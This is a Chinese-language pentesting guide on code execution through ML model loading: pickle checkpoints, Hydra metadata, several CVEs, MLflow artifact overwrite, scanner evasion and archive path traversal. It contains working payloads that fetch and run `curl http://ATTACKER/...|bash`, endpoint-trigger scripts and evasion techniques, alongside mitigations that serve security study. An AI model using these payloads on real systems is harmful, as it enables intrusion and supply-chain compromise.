# <span class="translation-source-anchor" id="models-rce"></span>RCE 模型

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>将模型加载到 RCE

机器学习模型通常以不同格式共享，例如 ONNX、TensorFlow、PyTorch 等。这些模型可以加载到开发者的机器或生产系统中使用。通常，模型不应包含恶意代码，但在某些情况下，模型可能会被用于在系统上执行任意代码，这是预期功能的一部分，或是由于模型加载库存在漏洞所致。

下表列出了此类别中具有代表性的漏洞：

| **框架 / 工具**        | **漏洞（如有 CVE 编号）**                                                    | **RCE 向量**                                                                                                                           | **参考资料**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch**（Python）        | *`torch.load` 中的不安全反序列化* **（CVE-2025-32434）**                                                              | 模型检查点中的恶意 pickle 会导致代码执行（绕过 `weights_only` 安全防护）                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**、**CVE-2022-1471**                                                                         | SSRF + 恶意模型下载会导致代码执行；管理 API 中的 Java 反序列化 RCE                                        | |
| **英伟达 Merlin Transformers4Rec** | 通过 `torch.load` 进行不安全的检查点反序列化 **（CVE-2025-23298）**                                           | 不受信任的检查点会在 `load_model_trainer_states_from_checkpoint` 期间触发 pickle reducer → 在 ML 工作进程中执行代码            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph**（SQLite/Redis 检查点存储器） | SQL 注入 + 不安全的 MessagePack 扩展钩子 **（CVE-2025-67644、CVE-2026-28277、CVE-2026-27022）** | 用户可控的 `filter` 键会注入 SQL/JSON 路径语法，`UNION SELECT` 伪造一个检查点行，随后 `msgpack` 反序列化会导入并调用攻击者选择的 Python 代码 | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678**（不安全的 YAML）<br> **CVE-2024-3660**（Keras Lambda）                                                      | 从 YAML 加载模型会使用 `yaml.unsafe_load`（执行代码）<br> 使用 **Lambda** 层加载模型会运行任意 Python 代码          | |
| TensorFlow（TFLite）         | **CVE-2022-23559**（TFLite 解析）                                                                                          | 精心构造的 `.tflite` 模型会触发整数溢出 → 堆损坏（可能导致 RCE）                                                      | |
| **Scikit-learn**（Python）   | **CVE-2020-13092**（joblib/pickle）                                                                                           | 通过 `joblib.load` 加载模型会执行 pickle 中攻击者的 `__reduce__` 载荷                                                   | |
| **NumPy**（Python）          | **CVE-2019-6446**（不安全的 `np.load`）*存在争议*                                                                              | `numpy.load` 默认允许包含 pickle 的对象数组——恶意 `.npy/.npz` 会触发代码执行                                            | |
| **ONNX / ONNX 运行时**     | **CVE-2022-25882**（目录遍历）<br> **CVE-2024-5187**（tar 遍历）                                                    | ONNX 模型的外部权重路径可逃逸出目录（读取任意文件）<br> 恶意 ONNX 模型 tar 可覆盖任意文件（导致 RCE） | |
| ONNX Runtime（设计风险）  | *（无 CVE）* ONNX 自定义算子 / 控制流                                                                                    | 包含自定义算子的模型需要加载攻击者的本机代码；复杂的模型图可能滥用逻辑来执行非预期计算   | |
| **NVIDIA Triton 服务器**    | **CVE-2023-31036**（路径遍历）                                                                                          | 启用 `--model-control` 后使用模型加载 API，可通过相对路径遍历写入文件（例如覆盖 `.bashrc` 以实现 RCE）    | |
| **GGML（GGUF 格式）**      | **CVE-2024-25664 … 25668**（多处堆溢出）                                                                         | 格式错误的 GGUF 模型文件会导致解析器发生堆缓冲区溢出，从而可在受害者系统上执行任意代码                     | |
| **Keras（旧格式）**   | *（无新 CVE）* 旧版 Keras H5 模型                                                                                         | 带 Lambda 层代码的恶意 HDF5（`.h5`）模型仍会在加载时执行代码（Keras 的 safe_mode 不适用于旧格式——“降级攻击”） | |
| **其他**（通用）        | *设计缺陷* – Pickle 序列化                                                                                         | 许多机器学习工具（例如基于 pickle 的模型格式、Python `pickle.load`）在没有采取缓解措施时，会执行嵌入模型文件中的任意代码 | |
| **NeMo / uni2TS / FlexTok（Hydra）** | 传递给 `hydra.utils.instantiate()` 的不可信元数据 **（CVE-2025-23304、CVE-2026-22584、FlexTok）** | 攻击者控制的模型元数据/配置将 `_target_` 设为任意可调用对象（例如 `builtins.exec`）→ 在加载期间执行，即使使用“安全”格式（`.safetensors`、`.nemo`、仓库中的 `config.json`）也是如此 | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

此外，还有一些基于 Python pickle 的模型，例如 [PyTorch](https://github.com/pytorch/pytorch/security) 使用的模型；如果加载时没有设置 `weights_only=True`，它们可用于在系统上执行任意代码。因此，任何基于 pickle 的模型都可能特别容易受到此类攻击，即使它们未列在上表中。

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>规避基于静态检查的 Pickle 检查点检测

调用不受限制的 `pickle.load()`、`joblib.load()` 或 `torch.load(..., weights_only=False)` 的模型加载路径，是代码执行入口，而不只是解析器。<sup>[[22]](#references)</sup>在 PyTorch 2.6 中， 如果未提供自定义 pickle 模块，`torch.load()` 默认使用 `weights_only=True`；以下示例需要使用不受限制的加载器，或由应用禁用此保护，才能加载不受支持的对象。<sup>[[4]](#references)</sup>静态扫描结果干净，并不会改变这一边界。<sup>[[21]](#references)</sup>

有关基本的 `__reduce__` 原语，请参阅 [Python pickle 反序列化](../pentesting-web/deserialization/#pickle)；有关运行时导入检查，请参阅 [Fickling 的机器学习导入允许列表](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling)。

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>注册可调用对象，然后用 `EXT2` 解析它

Pickle 可以通过 `REDUCE` 调用 `copyreg.add_extension`，将模块/名称对注册到攻击者选择的数字扩展代码下。之后，`EXT2` 会将该代码解析为可调用对象，而另一个 `REDUCE` 可以调用它。因此，关键的可调用对象并非 `GLOBAL` 或 `STACK_GLOBAL` 操作码的操作数。Binarly 使用 `multiprocessing.util.spawnv_passfds` 展示了这一点；在评估的五款扫描器中，有四款未能检测到它，而 SaferPickle 检测到了。注册表变更和 `EXT2` 解析发生在同一次反序列化操作中。<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

这只是操作码示意，并非完整的检查点：外层加载器必须接受外围的 pickle 流。只搜索 `GLOBAL` 操作数中的危险可调用对象的扫描器会漏掉后续查找；不支持 `EXT2` 的扫描器可能会在给出判定前就失败。严格的允许列表仍可能拒绝 `copyreg.add_extension` 本身。<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>将构造出的代码对象类型隐藏在普通函数之后

另一种 pickle 调用链可以从 `FunctionType` 获取 `type(copy.copy)`，并从 `CodeType` 获取 `type(copy.copy.__code__)`，然后根据提供的字节码构造代码对象，将其封装为函数并调用。已公开的变体通过 `__code__` 获取 `operator.methodcaller('__getattribute__', '__code__')`，因此 pickle 无需按名称导入任一构造器。其 `CodeType(...)` 字段布局和字节码因 CPython 版本而异；针对不同解释器构建的载荷可能会在执行前失败。SaferPickle 仍然标记了演示样本，但将其降级为 `suspicious`；其他四个受评估的扫描器都漏掉了它。<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>从 pickle 参数触发第二次模型加载

外层 pickle 可以调用 `torch.storage._load_from_bytes`，并将攻击者提供的序列化模型作为参数传入。该函数会调用 `torch.load(io.BytesIO(b), weights_only=False)`，因此嵌套模型会在不受仅加载权重限制的情况下反序列化，尽管对顶层操作码扫描器而言，它看起来只是传给某个可调用对象的字节。外层加载仍必须允许该可调用对象；`weights_only=True` 并不会自动让外层 pickle 接受它。不递归检查嵌套字节的扫描器可能会漏掉内部的 `GLOBAL`/`REDUCE` 调用链。<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>在加载时解析旧版 pickle 模块名

对于低于 3 的 pickle 协议，Python 默认的 `fix_imports=True` 会通过 `GLOBAL`，将指向 `commands.run` 的 `subprocess.run` 引用映射到 `_compat_pickle.IMPORT_MAPPING`。因此，将字面模块字符串与 `subprocess` 拒绝列表进行比对的扫描器可能会漏掉运行时的可调用对象。这要求加载器保留兼容性映射，并接受由此产生的调用参数。<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>让非 ZIP 检查点绕过仅支持 ZIP 的扫描器

格式选择可能独立于操作码检查而出错：Binarly 发现，ModelScan 0.8.8 会将 `.bin`、`.pt`、`.pth` 和 `.ckpt` 文件交给专用于 ZIP 的 PyTorch 扫描器，并跳过非 ZIP pickle 流，而不是回退到普通 pickle 扫描器。该报告还记录了一种旧版 TAR 模型布局，`torch.load()` 可以接受这种布局，但 ModelScan 和 JFrog 并未检查它。这些是特定扫描器版本的缺陷，并非所有模型扫描器都存在的问题。<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>在静态解析器读到格式错误的尾部之前执行

使用 `pickletools.genops()` 完整遍历 pickle 的扫描器，可能会在有效的 `REDUCE` 之后遇到截断的操作码并抛出异常。不受限制的反序列化器在遇到该尾部之前就已调用可调用对象，即使整个加载过程随后会抛出异常。据报告，该样本在会执行操作的 `BINUNICODE` 之后紧接着放置了被截断的 `REDUCE`，导致 `pickletools.genops()` 失败，而此前的文件写入副作用已经发生。只有当扫描器将解析错误视为无害或跳过该文件时，这种方式才能绕过扫描器。只有在无需成功返回模型、但副作用本身有意义时，这种方式才有用；要求完成加载的目标可能会拒绝该文件。<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Hydra 元数据 → RCE（即使使用 safetensors 也有效）

`hydra.utils.instantiate()` 会导入并调用配置/元数据对象中任意带点号的 `_target_`。当 Hugging Face Transformers 等库将**不受信任的模型元数据**传入`instantiate()`时， 攻击者可以提供可调用对象和参数，使其在模型加载过程中立即运行（无需 pickle）。<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Payload 示例（适用于 `.nemo` `model_config.yaml`、仓库 `config.json`，或 `.safetensors` 中的 `__metadata__`）：

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

要点：
- 在 NeMo `restore_from/from_pretrained`、uni2TS Hugging Face coders 和 FlexTok 加载器中，都会在模型初始化之前触发。
- Hydra 的字符串黑名单可通过替代导入路径（例如 `enum.bltns.eval`）或应用程序解析的名称（例如 `nemo.core.classes.common.os.system` → `posix`）绕过。<sup>[[14]](#references)</sup>
- FlexTok 还会使用 `ast.literal_eval` 解析字符串化的元数据，因此在调用 Hydra 之前即可造成 DoS（CPU/内存耗尽）。

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 通过 `torch.load` 在 InvokeAI 中实现 RCE（CVE-2024-12029）

`InvokeAI` 是一款广受欢迎的 Stable-Diffusion 开源 Web 界面。**5.3.1 – 5.4.2** 版本开放了 REST 端点 `/api/v2/models/install`，允许用户从任意 URL 下载并加载模型。<sup>[[1]](#references)</sup>

该端点最终会在内部调用：

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

当提供的文件是 **PyTorch 检查点（`*.ckpt`）** 时，`torch.load` 会执行**pickle 反序列化**。由于内容直接来自用户控制的 URL，攻击者可以在检查点中嵌入带有自定义 `__reduce__` 方法的恶意对象；该方法会在**反序列化期间**执行，从而在 InvokeAI 服务器上导致**远程代码执行（RCE）**。

该漏洞被分配了编号 **CVE-2024-12029**（CVSS 9.8，EPSS 61.17 %）。

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>利用过程演示

1. 创建恶意检查点：

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. 将 `payload.ckpt` 托管在你控制的 HTTP 服务器上（例如 `http://ATTACKER/payload.ckpt`）。
3. 触发存在漏洞的端点（无需身份验证）：

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. InvokeAI 下载文件时会调用 `torch.load()` → `os.system` gadget 随即运行，攻击者便可在 InvokeAI 进程的上下文中执行代码。

现成的漏洞利用程序：**Metasploit** 模块 `exploit/linux/http/invokeai_rce_cve_2024_12029` 可自动完成整个流程。<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>条件

•  InvokeAI 5.3.1-5.4.2（扫描标志默认值为 **false**）
•  攻击者可访问 `/api/v2/models/install`
•  进程拥有执行 shell 命令的权限

#### <span class="translation-source-anchor" id="mitigations"></span>缓解措施

* 升级到 **InvokeAI ≥ 5.4.3** – 此补丁默认设置 `scan=True`，并在反序列化前执行恶意软件扫描。<sup>[[2]](#references)</sup>
* 对于张量状态字典，请使用文档所述的 `torch.load(file, weights_only=True)` API。<sup>[[26]](#references)</sup> 这会限制反序列化，但无法防止拒绝服务攻击。<sup>[[4]](#references)</sup>
* 对模型来源实施允许列表或签名验证，并以最小权限运行服务。

> ⚠️ 请记住，**任何**基于 Python pickle 的格式（包括许多 `.pt`、`.pkl`、`.ckpt`、`.pth` 文件）从不可信来源反序列化时，本质上都不安全。

---

对于通过反向代理访问的旧版 InvokeAI，请将这些规则添加到现有的模型安装代理位置。Nginx 会在遇到第一个匹配规则时停止，因此 CI 允许列表必须放在 `deny all` 之前；如果顺序相反，也会阻止 CI 客户端。<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 NVIDIA Merlin Transformers4Rec 因不安全的 `torch.load` 导致远程代码执行（CVE-2025-23298）

NVIDIA 的 Transformers4Rec（Merlin 的一部分）暴露了一个不安全的检查点加载器，它会直接对用户提供的路径调用 `torch.load()`。由于 `torch.load` 依赖 Python `pickle`，攻击者控制的检查点可在反序列化期间通过 reducer 执行任意代码。<sup>[[5]](#references)</sup>

易受攻击的代码路径（修复前）：`transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`。

为何会导致远程代码执行：在 Python pickle 中，对象可以定义一个 reducer（`__reduce__`/`__setstate__`），返回可调用对象及其参数。反序列化时会执行该可调用对象。如果检查点中含有此类对象，它会在使用任何权重之前运行。

最简恶意检查点示例：

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

投递途径与影响范围：
- 通过代码仓库、存储桶或制品注册表共享的木马化检查点/模型
- 会自动加载检查点的自动恢复/部署流水线
- 代码会在训练/推理工作进程中执行，这些进程通常拥有较高权限（例如容器中的 root 权限）

修复：提交 [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)（PR #802）将直接调用 `torch.load()` 替换为受限的允许列表反序列化器，该反序列化器实现在 `transformers4rec/utils/serialization.py` 中。新的加载器会验证类型/字段，并防止在加载期间调用任意可调用对象。<sup>[[7]](#references)</sup>

针对 PyTorch 检查点的防护建议：
- 不要反序列化不可信数据。尽可能优先使用 [Safetensors](https://huggingface.co/docs/safetensors/index) 或 ONNX 等非可执行格式。
- 如果必须使用 PyTorch 序列化，请确保设置 `weights_only=True`（较新版本的 PyTorch 支持此选项），或使用类似 Transformers4Rec 补丁中的自定义允许列表反序列化器。<sup>[[4]](#references)</sup>
- 验证模型来源/签名，并对反序列化进行沙箱隔离（seccomp/AppArmor；使用非 root 用户；限制文件系统访问且禁止网络出站连接）。
- 检查点加载时，监控 ML 服务是否意外创建子进程；跟踪 `torch.load()`/`pickle` 的使用情况。

概念验证（POC）及漏洞/补丁参考：<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- 易受攻击的修补前加载器：https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- 恶意检查点概念验证：https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- 修补后的加载器：https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>示例 – 构造恶意 PyTorch 模型

- 创建模型：

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- 加载模型：

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>反序列化 Tencent FaceDetection-DSFD resnet（CVE-2025-13715 / ZDI-25-1183）

Tencent 的 FaceDetection-DSFD 提供了一个 `resnet` 端点，该端点会反序列化用户可控数据。ZDI 确认，远程攻击者可以诱使受害者加载恶意页面/文件，让其向该端点发送精心构造的序列化数据块，并以 `root` 身份触发反序列化，从而完全攻陷系统。

该利用流程与典型的 pickle 滥用类似：

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

反序列化期间可触达的任何 gadget（构造函数、`__setstate__`、框架回调等）都可以用同样的方式武器化，无论传输方式是 HTTP、WebSocket，还是放入受监视目录中的文件。



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>LangGraph 检查点器 SQLi → MessagePack RCE

这条攻击链颇有意思，因为攻击者**无需上传恶意模型文件**。相反，应用暴露了一个**AI 智能体持久化 API**（`get_state_history(..., filter=...)`），而用户输入会传递到检查点器查询构造器。

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. 元数据筛选器中的结构型 SQLi

一种易受攻击的 SQLite 写法如下：

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

该值稍后才会绑定，但 `query_key` 被拼接到**JSON 路径字符串**中，因此字典键中的 `'` 会跳出 `'$.{query_key}'` 并注入 SQL。同样的教训也适用于**JSON 路径、标识符、运算符、`LIMIT` 和 TTL 字段**：占位符只能保护值，不能保护查询语法结构。

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` 不仅能窃取数据，还能攻击下游处理环节

该查询会返回 `type` 和序列化后的 `checkpoint` 字节，随后这些内容会被用于：

```python
self.serde.loads_typed((type, checkpoint))
```

这意味着 `WHERE` 子句中的 SQLi 可以注入一个**伪造结果行**：

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

如果后续代码会解析、反序列化、写入或执行任何选取的列，就应将这些列对应到其处理环节。在此案例中，伪造行会将 SQLi 转化为**攻击者可控的反序列化**。

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. 不安全的 MessagePack 扩展钩子等同于代码 gadget

LangGraph 的 `msgpack` 路径使用了一个自定义扩展钩子，用于解包嵌套元组并执行：

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

因此，编码了等效于 `("os", "system", "id > /tmp/pwned")` 内容的 MessagePack 扩展对象会导入 `os`、解析出 `system` 并运行命令。审查 AI 框架时，应检查**自定义 MessagePack/JSON/pickle 复原器**是否存在动态导入、反射或任意可调用对象分派。

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. 智能体框架的实用审计模式

检查所有流入以下位置的用户可控输入：
- 状态历史记录 / 内存 / 重放 / 检查点列表 API
- 用于生成 SQL 或 Redis 查询片段的结构化筛选器构造器
- 自定义反序列化器（`pickle`、`msgpack`、`json` 对象钩子、YAML 构造器）
- 信任持久化层返回行的恢复路径

当不可信用户能够控制 `filter` 时，这条特定攻击链会影响使用 **SQLite** 或 **Redis** 检查点存储器的自托管 LangGraph 部署。披露中提及的修补版本为 `langgraph-checkpoint-sqlite 3.0.1+`、`langgraph 1.0.10+`、`langgraph-checkpoint-redis 1.0.2+` 和 `langgraph-checkpoint 4.0.1+`。<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>MLflow PyFunc 工件覆盖导致 pickle 远程代码执行

由 `PythonModel` 创建的 MLflow PyFunc 可以将序列化对象存储为 `python_model.pkl`。模型元数据将 `mlflow.pyfunc.model` 指定为加载器，而 MLflow 的实现使用此文件名来保存 Python 模型。因此，对工件存储的写入权限可能会导致代码在之后加载该模型的另一个应用程序中执行。<sup>[[17]](#references)[[18]](#references)</sup>

有效的攻击链是 **拥有工件写入权限 → 替换 pickle → 促使推理使用方重新加载它**。对于使用代理 `mlflow-artifacts:/...` 根路径的实验，请枚举实验、运行和模型工件路径。跟踪服务器在 `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup> 上开放了 `GET` 和 `PUT`。

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

只要使用方反序列化该工件，最简化的 reducer 就能执行命令。使用 `MLmodel` 中声明的 Python 版本生成载荷，可避免兼容性问题。<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

触发**加载现有模型**的操作，例如预测、评分或部署。不要先重新训练，因为训练可能会用新的模型替换恶意工件。应用程序报错并不能证明攻击未成功：reducer 返回的是命令的整数退出状态，而非可用的模型。先使用 ICMP 或 HTTP 回调等可观察的副作用进行验证，然后再替换为最终载荷。<sup>[[20]](#references)</sup>

评估期间，应区分创建运行的权限与覆盖其他运行所拥有工件的权限。检查身份验证和每次运行的更新权限，排查 `python_model.pkl` 的异常修改，并将模型来源和完整性视为执行边界的一部分。当前的 MLflow 代码还支持设置 `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false`，并建议使用代码形式的模型工件，而不是加载 cloudpickle 数据。<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>暴露的模型服务器和机器学习基础设施

加载恶意模型并非在机器学习基础设施上运行代码的唯一方式。作业提交 API、代码验证端点以及自托管 AI 服务的模型注册表拉取操作，都可能在没有任何模型文件的情况下导致代码执行。请参阅 [暴露的自托管 AI 服务](AI-Exposed-Self-Hosted-AI-Services.md)。

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>模型到路径遍历

正如[**这篇博客文章**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)中所述，不同 AI 框架使用的大多数模型格式都基于归档文件，通常是 `.zip`。因此，可能有人会利用这些格式发起路径遍历攻击，从而读取加载模型的系统中的任意文件。<sup>[[16]](#references)</sup>

例如，使用以下代码可以创建一个模型，在加载时于 `/tmp` 目录中创建文件：

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

或者，使用以下代码可以创建一个模型，在加载时创建指向 `/tmp` 目录的符号链接：

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>深入解析：Keras .keras 反序列化与 gadget 挖掘

如需深入了解 .keras 内部机制、Lambda 层 RCE、≤ 3.8 版本中的任意导入问题，以及修复后在允许列表中发现 gadget 的方法，请参阅：


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [OffSec 博客 – “CVE-2024-12029 – InvokeAI 对不可信数据的反序列化”](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [InvokeAI 补丁提交 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Rapid7 Metasploit 模块文档](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – torch.load 的安全注意事项](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [ZDI 博客 – CVE-2025-23298：在 NVIDIA Merlin 中获取远程代码执行](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [ZDI 公告：ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Transformers4Rec 补丁提交 b7eaea5（PR #802）](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [修补前的易受攻击加载器（gist）](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [恶意检查点概念验证（gist）](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [修补后的加载器（gist）](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Hugging Face 转换器](https://github.com/huggingface/transformers)
- [12] [Unit 42 – 利用现代 AI/ML 格式和库实现远程代码执行](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Hydra instantiate 文档](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Hydra 黑名单提交（RCE 警告）](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – 从 SQLi 到 RCE：利用 LangGraph 的检查点保存器](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [将 Archive Slip 漏洞转化为高价值 AI/ML 漏洞赏金](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Snyk 公告及 PyFunc 概念验证 – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [MLflow 源代码 – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [MLflow REST API – 制品下载和上传端点](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB：SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Binarly MLTracer 静态扫描器规避分类](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – 使用 MLTracer 检测恶意模型](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [PyTorch 存储 `_load_from_bytes` 实现](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [CPython pickle `find_class` 兼容性映射](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [CPython `_compat_pickle` 导入映射](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [PyTorch torch.load API](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
